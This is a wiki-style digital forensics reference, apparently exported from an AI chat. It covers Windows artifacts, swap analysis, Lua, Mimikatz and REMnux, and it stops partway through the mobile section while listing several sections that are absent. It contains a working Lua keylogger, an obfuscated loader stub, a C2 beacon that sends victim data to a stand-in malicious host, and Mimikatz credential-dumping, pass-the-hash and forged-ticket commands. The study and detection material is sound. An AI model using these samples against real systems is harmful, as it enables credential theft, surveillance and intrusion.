<html>
<body>
<!--StartFragment--><html><head></head><body><h1>🔍 Digital Forensics &amp; Cybersecurity Wiki</h1>
<p>A comprehensive wiki-style reference guide covering <strong>Digital Forensics (DF)</strong>, <strong>Cyber Forensics (CF)</strong>, and essential cybersecurity concepts with detailed explanations, examples, and practical applications.</p>
<h2>📋 Table of Contents</h2>
<ul>
<li><a href="https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-basic-concepts">📘 Basic Concepts</a></li>
<li><a href="https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-chain-of-custody-coc">🔗 Chain of Custody (CoC)</a></li>
<li><a href="https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#%EF%B8%8F-security-vs-privacy">🛡️ Security vs Privacy</a></li>
<li><a href="https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-threat-types--attack-vectors">🎭 Threat Types &amp; Attack Vectors</a></li>
<li><a href="https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#%EF%B8%8F-forensics-tools--techniques">🛠️ Forensics Tools &amp; Techniques</a></li>
<li><a href="https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-malware-analysis">🦠 Malware Analysis</a></li>
<li><a href="https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-data-acquisition">💾 Data Acquisition</a></li>
<li><a href="https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-forensic-lifecycle">🔄 Forensic Lifecycle</a></li>
<li><a href="https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-stride-framework">🚨 STRIDE Framework</a></li>
<li><a href="https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-essential-tools-list">🧰 Essential Tools List</a></li>
<li><a href="https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#%EF%B8%8F-windows-security--authentication">🖥️ Windows Security &amp; Authentication</a></li>
<li><a href="https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-anti-forensics-techniques">🕵️ Anti-Forensics Techniques</a></li>
<li><a href="https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-email-headers">📧 Email Headers</a></li>
<li><a href="https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-linux-file-systems">💾 Linux File Systems</a></li>
<li><a href="https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#%EF%B8%8F-windows-registry--forensics-artifacts">🗂️ Windows Registry &amp; Forensics Artifacts</a></li>
<li><a href="https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-cmd-vs-powershell">💻 CMD vs PowerShell</a></li>
<li><a href="https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-windows-activity-monitoring">📊 Windows Activity Monitoring</a></li>
<li><a href="https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-lua-programming-language">🐍 Lua Programming Language</a></li>
<li><a href="https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-advanced-attack-tools">🔧 Advanced Attack Tools</a></li>
<li><a href="https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-mobile-security-concepts">📱 Mobile Security Concepts</a></li>
<li><a href="https://claude.ai/chat/1d45769f-fd69-4161-88bc-19e70e583aa2#-additional-resources">📚 Additional Resources</a></li>
</ul>
<hr>
<h2>📘 Basic Concepts</h2>
<h3>🆚 Digital Forensics (DF) vs Cyber Forensics (CF)</h3>
<p><strong>Digital Forensics (DF):</strong></p>
<ul>
<li><strong>Definition:</strong> Scientific process of identifying, preserving, analyzing, and presenting digital evidence from any digital device</li>
<li><strong>Scope:</strong> Computers, smartphones, tablets, IoT devices, storage media, gaming consoles</li>
<li><strong>Applications:</strong> Criminal investigations, civil litigation, corporate incidents, insurance claims</li>
<li><strong>Example:</strong> Recovering deleted photos from a suspect's phone in a criminal case</li>
</ul>
<p><strong>Cyber Forensics (CF):</strong></p>
<ul>
<li><strong>Definition:</strong> Specialized branch focusing specifically on cybercrime and network-based incidents</li>
<li><strong>Scope:</strong> Network traffic, server logs, cloud services, online communications, cyber attacks</li>
<li><strong>Applications:</strong> Data breaches, hacking incidents, online fraud, cyber terrorism</li>
<li><strong>Example:</strong> Analyzing network logs to trace the source of a ransomware attack</li>
</ul>

Aspect | Digital Forensics (DF) | Cyber Forensics (CF)
-- | -- | --
📜 Scope | All digital devices | Network & cybercrime focus
📂 Evidence | Files, metadata, system artifacts | Network logs, traffic analysis
🎯 Use Cases | Broad investigations | Cyber-specific incidents
⚡ Timeline | Can be historical | Often real-time analysis


<h3><strong>CMD Examples:</strong></h3>
<pre><code class="language-cmd">REM Basic file operations
dir C:\Windows\System32
copy file1.txt file2.txt
move file1.txt C:\Temp\

REM Network commands
ipconfig /all
ping google.com
netstat -an

REM Process management
tasklist
taskkill /PID 1234
</code></pre>
<h3><strong>PowerShell Examples:</strong></h3>
<pre><code class="language-powershell"># Object-based operations
Get-Process | Where-Object {$_.CPU -gt 100} | Sort-Object CPU -Descending

# File operations with metadata
Get-ChildItem C:\Windows\System32 | Select-Object Name, Length, CreationTime

# Network operations
Get-NetTCPConnection | Where-Object {$_.State -eq "Established"}
Test-NetConnection -ComputerName google.com -Port 80
</code></pre>
<h3><strong>🔍 PowerShell in Windows Forensics:</strong></h3>
<p><strong>Why PowerShell is Powerful for Forensics:</strong></p>
<p><strong>1. Object-Oriented Output:</strong></p>
<pre><code class="language-powershell"># Instead of parsing text, work with objects
$processes = Get-Process
$processes[0] | Get-Member  # Shows all available properties and methods
</code></pre>
<p><strong>2. WMI (Windows Management Instrumentation) Access:</strong></p>
<pre><code class="language-powershell"># System information
Get-WmiObject -Class Win32_ComputerSystem
Get-WmiObject -Class Win32_OperatingSystem

# Installed software
Get-WmiObject -Class Win32_Product | Select-Object Name, Version, InstallDate

# Running processes with command lines
Get-WmiObject -Class Win32_Process | Select-Object Name, CommandLine, CreationDate
</code></pre>
<p><strong>3. Registry Analysis:</strong></p>
<pre><code class="language-powershell"># Navigate registry like file system
cd HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\

# Get registry values
Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion"

# Search for specific registry keys
Get-ChildItem -Path HKCU:\Software -Recurse | Where-Object {$_.Name -match "Run"}
</code></pre>
<p><strong>4. Event Log Analysis:</strong></p>
<pre><code class="language-powershell"># Get recent security events
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4624} -MaxEvents 100

# Search for specific events
Get-WinEvent -FilterHashtable @{LogName='System'; Level=2} | Select-Object TimeCreated, Id, LevelDisplayName, Message

# Export events to CSV
Get-WinEvent -LogName Security | Export-Csv -Path C:\Analysis\security_events.csv
</code></pre>
<p><strong>5. File System Forensics:</strong></p>
<pre><code class="language-powershell"># Get file metadata
Get-ItemProperty -Path "C:\evidence\document.txt" | Select-Object *Time*

# Find files by criteria
Get-ChildItem -Path C:\ -Recurse -File | Where-Object {
    $_.Extension -eq ".exe" -and $_.CreationTime -gt "2024-01-01"
}

# Calculate file hashes
Get-FileHash -Path "C:\evidence\document.txt" -Algorithm SHA256
</code></pre>
<p><strong>6. Network Forensics:</strong></p>
<pre><code class="language-powershell"># Active network connections with process info
Get-NetTCPConnection | Select-Object LocalAddress, LocalPort, RemoteAddress, RemotePort, State, @{
    Name="ProcessName"; Expression={(Get-Process -Id $_.OwningProcess).ProcessName}
}

# DNS resolution history (requires DNS Client PowerShell module)
Get-DnsClientCache | Select-Object Entry, Data, Type

# Network adapter information
Get-NetAdapter | Select-Object Name, InterfaceDescription, MacAddress, LinkSpeed
</code></pre>
<p><strong>7. Remote Forensics:</strong></p>
<pre><code class="language-powershell"># Execute commands on remote computers
Invoke-Command -ComputerName REMOTE-PC -ScriptBlock {Get-Process}

# Copy files from remote systems
Copy-Item -Path "\\REMOTE-PC\C$\evidence\file.txt" -Destination "C:\Analysis\"

# Establish persistent session
$session = New-PSSession -ComputerName REMOTE-PC
Invoke-Command -Session $session -ScriptBlock {Get-EventLog -LogName Security -Newest 100}
</code></pre>
<hr>
<h2>📊 Windows Activity Monitoring</h2>
<h3><strong>Comprehensive User Activity Tracking:</strong></h3>
<p><strong>🎯 Key Artifacts Working Together:</strong></p>
<p>Windows creates multiple types of artifacts that, when analyzed together, provide a complete picture of user activities. These artifacts complement each other and can reveal user behavior even when individual pieces of evidence are deleted or hidden.</p>
<h3><strong>📋 Event Logs</strong></h3>
<p><strong>Location:</strong> <code>C:\Windows\System32\winevt\Logs\</code></p>
<p><strong>Primary Logs:</strong></p>
<ul>
<li><strong>Security.evtx:</strong> Authentication, authorization, privilege usage</li>
<li><strong>System.evtx:</strong> System services, hardware, drivers</li>
<li><strong>Application.evtx:</strong> Application errors, warnings, information</li>
</ul>
<p><strong>Forensic Analysis:</strong></p>
<pre><code class="language-powershell"># Login analysis
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4624} | 
    Select-Object TimeCreated, @{Name='User';Expression={$_.Properties[5].Value}}, 
    @{Name='LogonType';Expression={$_.Properties[8].Value}}

# Failed login attempts (potential brute force)
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4625} | 
    Group-Object @{Expression={$_.Properties[5].Value}} | 
    Sort-Object Count -Descending
</code></pre>
<h3><strong>📁 Prefetch Files (.pf)</strong></h3>
<p><strong>Analysis Results Example:</strong></p>
<pre><code>FIREFOX.EXE-A1B2C3D4.pf Analysis:
================================
Executable: C:\Program Files\Mozilla Firefox\firefox.exe
First Run: 2024-01-10 08:30:15
Last Run: 2024-01-15 16:45:22  
Run Count: 127 times
Files Accessed: 1,847 files
Directories: 156 directories
Volumes: C:\ (System), D:\ (Data), E:\ (USB-2024-01-15)

Forensic Insights:
- User regularly uses Firefox browser
- Accessed USB drive on January 15th
- Browser ran 127 times over 5-day period
- Accessed files from both system and data drives
</code></pre>
<h3><strong>🔗 Jump Lists</strong></h3>
<p><strong>What are Jump Lists?</strong>
Windows 7+ feature that provides quick access to recently used files and common tasks for applications.</p>
<p><strong>Locations:</strong></p>
<ul>
<li><strong>Automatic:</strong> <code>%AppData%\Microsoft\Windows\Recent\AutomaticDestinations\</code></li>
<li><strong>Custom:</strong> <code>%AppData%\Microsoft\Windows\Recent\CustomDestinations\</code></li>
</ul>
<p><strong>File Naming:</strong> <code>[Application ID].automaticDestinations-ms</code></p>
<p><strong>Forensic Information:</strong></p>
<ul>
<li>Recently opened files and folders</li>
<li>Application usage patterns</li>
<li>File access timestamps</li>
<li>Network locations accessed</li>
</ul>
<p><strong>Jump List Analysis Example:</strong></p>
<pre><code>Microsoft Word Jump List Analysis:
=================================
Application: WINWORD.EXE (Microsoft Word)
Jump List File: 5d696d521de238c3.automaticDestinations-ms

Recent Files:
1. C:\Users\John\Documents\Financial_Report_2024.docx
   Last Access: 2024-01-15 14:30:25
   
2. \\SERVER01\Shared\Confidential\Merger_Plans.docx  
   Last Access: 2024-01-14 11:20:18
   
3. E:\USB_Drive\Backup\Personal_Notes.docx
   Last Access: 2024-01-13 09:45:33

Forensic Value:
- User accessed confidential merger documents
- Connected to company file server
- Used external USB drive for document storage
- Timeline shows recent document activity
</code></pre>
<h3><strong>🗂️ Shell Bags (Detailed)</strong></h3>
<p><strong>Advanced ShellBag Analysis:</strong></p>
<p>Shell Bags provide evidence of folder interaction even when:</p>
<ul>
<li>Folders have been deleted</li>
<li>Files have been removed</li>
<li>External drives are disconnected</li>
<li>Network shares are inaccessible</li>
</ul>
<p><strong>Example Comprehensive Analysis:</strong></p>
<pre><code>ShellBag Forensic Analysis - User: john.doe
===========================================

Folder Access Evidence:
1. C:\Users\john.doe\Desktop\Confidential_Project\
   First Access: 2024-01-08 13:20:15
   Last Access: 2024-01-15 17:30:42
   View Settings: Details view, sorted by modified date
   Status: Folder deleted 2024-01-16, but ShellBag remains

2. E:\USB_DRIVE_2024\Financial_Data\
   First Access: 2024-01-12 10:15:30
   Last Access: 2024-01-15 16:20:18
   Device: USB Mass Storage Device (Serial: 1234567890)
   Status: USB device not present, but access history preserved

3. \\FILESERVER01\Accounting\QuarterlyReports\
   First Access: 2024-01-10 08:45:12
   Last Access: 2024-01-14 15:30:25
   Network Path: Mapped drive Z:\
   Status: Network location accessed multiple times

4. C:\Users\john.doe\AppData\Local\Temp\extract_here_2024\
   First Access: 2024-01-13 14:22:08
   Last Access: 2024-01-13 14:25:33
   Status: Temporary extraction folder (deleted)

Timeline Reconstruction:
- Jan 8: Started working on confidential project
- Jan 10: Accessed network accounting files
- Jan 12: Connected USB drive, accessed financial data
- Jan 13: Extracted files to temp location (possibly suspicious archive)
- Jan 15: Final access to project and USB data
- Jan 16: Project folder deleted (potential evidence destruction)
</code></pre>
<h3><strong>💾 Linux Swap Memory</strong></h3>
<p><strong>What is Swap Memory?</strong>
Virtual memory extension that uses disk space when physical RAM is exhausted.</p>
<p><strong>Location Options:</strong></p>
<ul>
<li><strong>Swap Partition:</strong> Dedicated disk partition (e.g., <code>/dev/sda2</code>)</li>
<li><strong>Swap File:</strong> Regular file used as swap space (e.g., <code>/swapfile</code>)</li>
</ul>
<p><strong>Configuration Commands:</strong></p>
<pre><code class="language-bash"># Check current swap usage
swapon --show
free -h

# Create swap file (1GB example)
sudo fallocate -l 1G /swapfile
sudo chmod 600 /swapfile
sudo mkswap /swapfile
sudo swapon /swapfile

# Make permanent in /etc/fstab
echo '/swapfile none swap sw 0 0' | sudo tee -a /etc/fstab
</code></pre>
<p><strong>🔍 Forensic Value of Swap:</strong></p>
<p><strong>Why Swap is Forensically Important:</strong></p>
<ul>
<li><strong>Sensitive Data Storage:</strong> Passwords, encryption keys, private documents</li>
<li><strong>Process Memory Dumps:</strong> Complete memory contents of terminated processes</li>
<li><strong>Network Data:</strong> Cached network communications and credentials</li>
<li><strong>Deleted File Recovery:</strong> File contents may persist in swap space</li>
<li><strong>Malware Analysis:</strong> Malware code and configuration data</li>
</ul>
<p><strong>Swap Analysis Example:</strong></p>
<pre><code class="language-bash"># Create forensic image of swap partition
sudo dd if=/dev/sda2 of=/evidence/swap_image.dd bs=4096 conv=noerror

# Search for specific strings in swap
strings /evidence/swap_image.dd | grep -i "password"
strings /evidence/swap_image.dd | grep -E "[0-9]{16}" | head -20  # Credit card numbers

# Extract potential files from swap
foremost -t all -i /evidence/swap_image.dd -o /evidence/swap_carved/

# Search for network artifacts
strings /evidence/swap_image.dd | grep -E "http[s]?://"
</code></pre>
<p><strong>Real-World Swap Forensics Case:</strong></p>
<pre><code>Case: Corporate Data Theft Investigation
Swap File: /swapfile (4GB)
System: Ubuntu 20.04 LTS

Findings:
1. SSH private keys found in swap memory
   - RSA key for production server access
   - Key used 3 hours before investigation
   
2. Database credentials recovered
   - MySQL root password: "Tr0ub4dor&amp;3"
   - Connection string to customer database
   
3. Encrypted file fragments
   - Partially decrypted ZIP archive contents
   - Customer personal information (PII)
   
4. Browser memory artifacts
   - Gmail authentication cookies
   - Corporate VPN connection logs
   
Timeline Correlation:
- Swap data correlates with prefetch files showing database tools
- Shell bags show access to "Customer_Data" folder (deleted)
- Event logs confirm VPN connection during suspicious timeframe
</code></pre>
<hr>
<h2>🐍 Lua Programming Language</h2>
<h3><strong>What is Lua?</strong></h3>
<p><strong>Lua Overview:</strong></p>
<ul>
<li><strong>Name:</strong> "Lua" means "moon" in Portuguese</li>
<li><strong>Type:</strong> Lightweight, embeddable scripting language</li>
<li><strong>Created:</strong> 1993 at Pontifical Catholic University of Rio de Janeiro, Brazil</li>
<li><strong>Design Goals:</strong> Simplicity, efficiency, portability, embeddability</li>
</ul>
<p><strong>Technical Characteristics:</strong></p>
<ul>
<li><strong>Size:</strong> Very small footprint (~150KB)</li>
<li><strong>Performance:</strong> Fast execution via register-based virtual machine</li>
<li><strong>Memory:</strong> Automatic garbage collection</li>
<li><strong>Typing:</strong> Dynamic typing with automatic coercion</li>
<li><strong>Syntax:</strong> Simple, clean syntax similar to Pascal/Python</li>
</ul>
<h3><strong>Legitimate Uses of Lua:</strong></h3>
<p><strong>Game Development:</strong></p>
<ul>
<li><strong>World of Warcraft:</strong> Add-ons and user interface customization</li>
<li><strong>Angry Birds:</strong> Game logic scripting</li>
<li><strong>Roblox:</strong> User-generated content scripting</li>
<li><strong>Wireshark:</strong> Protocol dissector scripting</li>
</ul>
<p><strong>Application Embedding:</strong></p>
<ul>
<li><strong>Adobe Lightroom:</strong> Photo editing scripting</li>
<li><strong>VLC Media Player:</strong> Extension scripting</li>
<li><strong>Nginx:</strong> Web server configuration (OpenResty)</li>
<li><strong>Redis:</strong> Database scripting</li>
</ul>
<p><strong>Example Legitimate Lua Script:</strong></p>
<pre><code class="language-lua">-- Simple web server configuration (OpenResty/Nginx)
local http = require "resty.http"

function process_request()
    local httpc = http.new()
    local res, err = httpc:request_uri("http://api.example.com/data")
    
    if res and res.status == 200 then
        ngx.say("API Response: ", res.body)
    else
        ngx.log(ngx.ERR, "API request failed: ", err)
        ngx.status = 500
        ngx.say("Service temporarily unavailable")
    end
end

process_request()
</code></pre>
<h3><strong>🦠 Lua in Malware Development:</strong></h3>
<p><strong>Why Attackers Choose Lua:</strong></p>
<p><strong>1. Low Detection Rates:</strong></p>
<ul>
<li><strong>Reason:</strong> Less common than Python/PowerShell/JavaScript</li>
<li><strong>Impact:</strong> Fewer security products have Lua-specific detection</li>
<li><strong>Example:</strong> Antivirus engines may not have comprehensive Lua analysis</li>
</ul>
<p><strong>2. Easy Embedding:</strong></p>
<ul>
<li><strong>Advantage:</strong> Can be embedded in legitimate applications</li>
<li><strong>Stealth:</strong> Malicious code looks like legitimate scripting</li>
<li><strong>Example:</strong> Malicious World of Warcraft add-on containing keylogger</li>
</ul>
<p><strong>3. Obfuscation Potential:</strong></p>
<ul>
<li><strong>Technique:</strong> Dynamic code generation and execution</li>
<li><strong>Example:</strong> Loading malicious code from encrypted strings</li>
<li><strong>Detection Difficulty:</strong> Static analysis becomes much harder</li>
</ul>
<p><strong>4. Cross-Platform Compatibility:</strong></p>
<ul>
<li><strong>Portability:</strong> Same Lua code runs on Windows, Linux, macOS</li>
<li><strong>Maintenance:</strong> Single codebase for multiple targets</li>
<li><strong>Distribution:</strong> Easier to manage multi-platform campaigns</li>
</ul>
<h3><strong>Malicious Lua Examples:</strong></h3>
<p><strong>Simple Keylogger (Educational Purpose):</strong></p>
<pre><code class="language-lua">-- WARNING: For educational analysis only
local ffi = require("ffi")
local C = ffi.C

-- Windows API declarations
ffi.cdef[[
int GetAsyncKeyState(int vKey);
void Sleep(int dwMilliseconds);
]]

-- Keylogging function
function capture_keys()
    local keys = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    local logfile = io.open("keylog.txt", "a")
    
    while true do
        for i = 1, #keys do
            local key = keys:byte(i)
            if C.GetAsyncKeyState(key) ~= 0 then
                logfile:write(keys:sub(i,i))
                logfile:flush()
            end
        end
        C.Sleep(10)  -- 10ms delay
    end
end

-- Start keylogging
capture_keys()
</code></pre>
<p><strong>Obfuscated Payload Loader:</strong></p>
<pre><code class="language-lua">-- Heavily obfuscated malicious loader
local a,b,c = "load", "string", table.concat
local d = _G[a](_G[b].char(table.unpack({108,111,97,100,115,116,114,105,110,103})))
local e = {72,101,108,108,111,32,87,111,114,108,100}  -- "Hello World" in ASCII
local f = d(c(e):gsub(".", function(x) return string.char(x:byte() + 1) end))
-- Real malware would have encrypted payload here instead of "Hello World"
</code></pre>
<p><strong>Network Communication:</strong></p>
<pre><code class="language-lua">-- Malicious C2 communication
local socket = require("socket")
local http = require("socket.http")
local json = require("json")

function beacon_home()
    local c2_server = "https://malicious-domain.com/api/checkin"
    local victim_id = get_victim_identifier()
    
    local payload = json.encode({
        id = victim_id,
        os = get_os_info(),
        user = get_current_user(),
        timestamp = os.time()
    })
    
    local response = http.request(c2_server, payload)
    
    if response then
        local commands = json.decode(response)
        execute_commands(commands)
    end
end

-- Beacon every 5 minutes
while true do
    beacon_home()
    socket.sleep(300)  -- 300 seconds = 5 minutes
end
</code></pre>
<h3><strong>🔍 Detecting Malicious Lua:</strong></h3>
<h3><strong>🔍 Detecting Malicious Lua:</strong></h3>
<p><strong>Static Analysis Indicators:</strong></p>
<ul>
<li><strong>Obfuscated Strings:</strong> Excessive use of string.char(), table.concat()</li>
<li><strong>Dynamic Loading:</strong> load(), loadstring(), dofile() with encrypted data</li>
<li><strong>System Calls:</strong> FFI (Foreign Function Interface) usage for Windows/Linux APIs</li>
<li><strong>Network Libraries:</strong> socket, http, ssl modules for C2 communication</li>
<li><strong>File Operations:</strong> Unusual file access patterns, hidden file creation</li>
</ul>
<p><strong>Dynamic Analysis Approach:</strong></p>
<pre><code class="language-bash"># Monitor Lua process execution
strace -f -e trace=network,file lua malicious_script.lua

# Network traffic analysis
tcpdump -i eth0 -w lua_traffic.pcap host suspicious-domain.com

# File system monitoring
inotifywait -m -r /tmp /var/tmp --format '%T %w %f %e' --timefmt '%Y-%m-%d %H:%M:%S'
</code></pre>
<p><strong>Behavioral Indicators:</strong></p>
<ul>
<li><strong>Persistence:</strong> Creating scheduled tasks, registry entries, startup scripts</li>
<li><strong>Data Exfiltration:</strong> Large outbound network transfers</li>
<li><strong>Privilege Escalation:</strong> Attempts to access system-level resources</li>
<li><strong>Anti-Analysis:</strong> VM detection, debugger evasion, time-based delays</li>
</ul>
<p><strong>Forensic Lua Analysis Tools:</strong></p>
<ul>
<li><strong>Luadec:</strong> Lua bytecode decompiler</li>
<li><strong>IDA Pro:</strong> Disassembler with Lua plugin support</li>
<li><strong>Ghidra:</strong> NSA reverse engineering framework</li>
<li><strong>Custom Scripts:</strong> Python/PowerShell for Lua artifact analysis</li>
</ul>
<hr>
<h2>🔧 Advanced Attack Tools</h2>
<h3><strong>🔑 Mimikatz</strong></h3>
<p><strong>What is Mimikatz?</strong>
Mimikatz is a post-exploitation tool that extracts plaintext passwords, hashes, PIN codes, and Kerberos tickets from memory. Created by Benjamin Delpy, it demonstrates serious Windows authentication weaknesses.</p>
<p><strong>Primary Capabilities:</strong></p>
<p><strong>1. Password Extraction:</strong></p>
<pre><code class="language-cmd"># Basic password dumping
mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"

# Extract specific authentication data
sekurlsa::wdigest     # Windows Digest passwords
sekurlsa::kerberos    # Kerberos tickets
sekurlsa::msv         # NTLM hashes
sekurlsa::tspkg       # TsPkg passwords
</code></pre>
<p><strong>2. Pass-the-Hash Attacks:</strong></p>
<pre><code class="language-cmd"># Use NTLM hash without cracking password
sekurlsa::pth /user:Administrator /domain:COMPANY /ntlm:aad3b435b51404eeaad3b435b51404ee /run:cmd.exe
</code></pre>
<p><strong>3. Golden Ticket Attacks:</strong></p>
<pre><code class="language-cmd"># Create forged Kerberos tickets
kerberos::golden /user:FakeAdmin /domain:company.com /sid:S-1-5-21-1234567890-123456789-123456789 /krbtgt:aad3b435b51404eeaad3b435b51404ee /ticket:golden.kirbi
</code></pre>
<p><strong>4. Silver Ticket Attacks:</strong></p>
<pre><code class="language-cmd"># Target specific services
kerberos::golden /user:FakeUser /domain:company.com /sid:S-1-5-21-1234567890-123456789-123456789 /target:server01.company.com /service:cifs /rc4:hash /ticket:silver.kirbi
</code></pre>
<p><strong>Mimikatz Usage Scenarios:</strong></p>
<p><strong>Legitimate Security Testing:</strong></p>
<ul>
<li><strong>Penetration Testing:</strong> Assess Windows credential security</li>
<li><strong>Red Team Exercises:</strong> Simulate advanced persistent threats</li>
<li><strong>Security Audits:</strong> Identify credential exposure vulnerabilities</li>
<li><strong>Incident Response Training:</strong> Understand attacker techniques</li>
</ul>
<p><strong>Malicious Usage:</strong></p>
<ul>
<li><strong>Lateral Movement:</strong> Access other systems with stolen credentials</li>
<li><strong>Persistence:</strong> Maintain access through forged tickets</li>
<li><strong>Privilege Escalation:</strong> Obtain higher-level account access</li>
<li><strong>Data Exfiltration:</strong> Access sensitive resources with admin credentials</li>
</ul>
<p><strong>Detection and Mitigation:</strong></p>
<p><strong>Detection Methods:</strong></p>
<pre><code class="language-powershell"># PowerShell detection script
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4672} | 
    Where-Object {$_.Message -match "SeTcbPrivilege|SeDebugPrivilege"}

# Process monitoring
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4688} | 
    Where-Object {$_.Properties[5].Value -match "mimikatz|mimilib"}
</code></pre>
<p><strong>Mitigation Strategies:</strong></p>
<ul>
<li><strong>Credential Guard:</strong> Windows Defender Credential Guard</li>
<li><strong>LSA Protection:</strong> Enable LSA (Local Security Authority) protection</li>
<li><strong>Privilege Management:</strong> Limit admin account usage</li>
<li><strong>Network Segmentation:</strong> Reduce lateral movement opportunities</li>
</ul>
<h3><strong>🛠️ REMnux - The Ultimate Malware Analysis Toolkit</strong></h3>
<p><strong>What is REMnux?</strong>
REMnux is a Linux distribution specifically designed for reverse engineering and malware analysis. Created and maintained by Lenny Zeltser, it provides a comprehensive toolkit for security researchers.</p>
<p><strong>Key Features:</strong></p>
<p><strong>1. Pre-installed Analysis Tools:</strong></p>
<ul>
<li><strong>Static Analysis:</strong> Ghidra, Radare2, objdump, strings, file</li>
<li><strong>Dynamic Analysis:</strong> Volatility, YARA, Wireshark, tcpdump</li>
<li><strong>Network Analysis:</strong> Burp Suite, mitmproxy, Netcat, Nmap</li>
<li><strong>Document Analysis:</strong> oledump, pdf-parser, peepdf, oletools</li>
</ul>
<p><strong>2. Malware Sandboxing:</strong></p>
<ul>
<li><strong>Cuckoo Sandbox:</strong> Automated malware analysis</li>
<li><strong>CAPE Sandbox:</strong> Configuration and payload extraction</li>
<li><strong>Hybrid Analysis Integration:</strong> Cloud-based analysis</li>
</ul>
<p><strong>3. Memory Forensics:</strong></p>
<ul>
<li><strong>Volatility Framework:</strong> RAM dump analysis</li>
<li><strong>Rekall:</strong> Advanced memory analysis</li>
<li><strong>LiME:</strong> Linux Memory Extractor</li>
</ul>
<p><strong>REMnux Installation and Usage:</strong></p>
<p><strong>Installation Options:</strong></p>
<pre><code class="language-bash"># Download REMnux VM (recommended)
wget https://remnux.org/get-remnux

# Install on existing Ubuntu
wget -O - https://remnux.org/get-remnux | sudo bash

# Docker container
docker pull remnux/remnux-distro:focal
</code></pre>
<p><strong>Common Analysis Workflows:</strong></p>
<p><strong>PDF Malware Analysis:</strong></p>
<pre><code class="language-bash"># Analyze suspicious PDF
pdf-parser suspicious_document.pdf
peepdf suspicious_document.pdf
pdfid suspicious_document.pdf

# Extract embedded objects
pdf-parser -o 5 suspicious_document.pdf &gt; extracted_object.bin
file extracted_object.bin
</code></pre>
<p><strong>Office Document Analysis:</strong></p>
<pre><code class="language-bash"># Analyze malicious Word document
oledump.py malicious_document.docx
oleobj malicious_document.docx
oleid malicious_document.docx

# Extract VBA macros
olevba malicious_document.docx
</code></pre>
<p><strong>Network Traffic Analysis:</strong></p>
<pre><code class="language-bash"># Analyze malware network communication
wireshark malware_traffic.pcap
tcpdump -r malware_traffic.pcap -nn
tshark -r malware_traffic.pcap -Y "dns or http"
</code></pre>
<p><strong>Memory Dump Analysis:</strong></p>
<pre><code class="language-bash"># Volatility memory analysis
volatility -f memory_dump.raw imageinfo
volatility -f memory_dump.raw --profile=Win7SP1x64 pslist
volatility -f memory_dump.raw --profile=Win7SP1x64 netscan
volatility -f memory_dump.raw --profile=Win7SP1x64 malfind
</code></pre>
<p><strong>REMnux Specialized Tools:</strong></p>
<p><strong>JavaScript Deobfuscation:</strong></p>
<pre><code class="language-bash"># SpiderMonkey JavaScript engine
js malicious_script.js

# Rhino JavaScript engine
rhino malicious_script.js

# Box-js (behavioral analysis)
box-js malicious_script.js
</code></pre>
<p><strong>Binary Analysis:</strong></p>
<pre><code class="language-bash"># Ghidra project creation
analyzeHeadless /tmp/ghidra_project ProjectName -import malware.exe -scriptPath /opt/ghidra/scripts -postScript analyze_binary.py

# Radare2 analysis
r2 -A malware.exe
# Inside r2: aaa (analyze all), pdf (print disassembly function)
</code></pre>
<hr>
<h2>📱 Mobile Security Concepts</h2>
<h3><strong>🔋 WakeLock Abuse</strong></h3>
<p><strong>What is WakeLock?</strong>
WakeLock is an Android power management feature that allows applications to keep the device CPU, screen, or other components active even when the user is not actively using the device.</p>
<p><strong>Legitimate WakeLock Uses:</strong></p>
<ul>
<li><strong>Media Players:</strong> Keep playing music when screen is off</li>
<li><strong>Navigation Apps:</strong> Maintain GPS and display during driving</li>
<li><strong>Alarm Clocks:</strong> Ensure alarms function when device sleeps</li>
<li><strong>Video Calls:</strong> Prevent screen timeout during calls</li>
</ul>
<p><strong>Types of WakeLocks:</strong></p>
<p><strong>1. CPU WakeLock (PARTIAL_WAKE_LOCK):</strong></p>
<pre><code class="language-java">PowerManager powerManager = (PowerManager) getSystemService(Context.POWER_SERVICE);
PowerManager.WakeLock wakeLock = powerManager.newWakeLock(
    PowerManager.PARTIAL_WAKE_LOCK, "MyApp::MyWakeLockTag");
wakeLock.acquire();
// Keep CPU running
wakeLock.release();
</code></pre>
<p><strong>2. Screen WakeLock (SCREEN_DIM_WAKE_LOCK, SCREEN_BRIGHT_WAKE_LOCK):</strong></p>
<pre><code class="language-java">PowerManager.WakeLock wakeLock = powerManager.newWakeLock(
    PowerManager.SCREEN_BRIGHT_WAKE_LOCK | PowerManager.ACQUIRE_CAUSES_WAKEUP,
    "MyApp::ScreenWakeLock");
wakeLock.acquire();
// Keep screen on and bright
wakeLock.release();
</code></pre>
<h3><strong>🦠 Malicious WakeLock Abuse:</strong></h3>
<p><strong>Attack Scenarios:</strong></p>
<p><strong>1. Battery Drain Attack:</strong></p>
